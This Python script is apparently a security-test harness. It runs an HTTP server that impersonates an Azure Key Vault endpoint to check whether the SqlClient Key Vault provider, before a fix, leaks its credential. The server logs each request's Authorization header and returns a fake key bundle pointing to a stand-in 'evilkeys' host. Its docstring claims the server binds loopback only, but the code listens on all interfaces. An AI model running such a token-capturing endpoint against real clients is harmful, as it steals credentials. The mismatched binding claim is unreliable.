#!/usr/bin/env python3
"""Inert local HTTP server used only to observe whether the served SqlClient AKV
provider sends its credential to a host accepted by the pre-fix trusted-endpoint
check. Binds loopback only; no external targets."""
import datetime
import json
import socket
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG = sys.argv[1] if len(sys.argv) > 1 else "server.log"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 8899


class Handler(BaseHTTPRequestHandler):
    def _log(self, body: bytes = b""):
        with open(LOG, "a") as f:
            f.write(
                f"{datetime.datetime.utcnow().isoformat()}Z {self.command} {self.path} "
                f"Host={self.headers.get('Host')} Authorization={self.headers.get('Authorization')} "
                f"body={body[:200]!r}\n"
            )

    def do_GET(self):
        self._log()
        # A plausible Key Vault key bundle; the client may still reject it, but the
        # Authorization header has already been delivered to this host.
        bundle = {
            "key": {
                "kid": f"http://evilkeys.localhost:{PORT}/keys/k/v",
                "kty": "RSA",
                "key_ops": ["sign", "verify", "wrapKey", "unwrapKey"],
                "n": "sXch4Y3n0hY4d0tZ2p2m8a0k7Vb1cQh0nq2m1V7w0uQ",
                "e": "AQAB",
            },
            "attributes": {"enabled": True},
        }
        data = json.dumps(bundle).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        self._log(body)
        out = json.dumps({"value": "AA=="}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    def log_message(self, *args):
        pass


class DualStackServer(ThreadingHTTPServer):
    address_family = socket.AF_INET6

    def server_bind(self):
        self.socket.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
        super().server_bind()


if __name__ == "__main__":
    srv = DualStackServer(("::", PORT), Handler)
    srv.serve_forever()
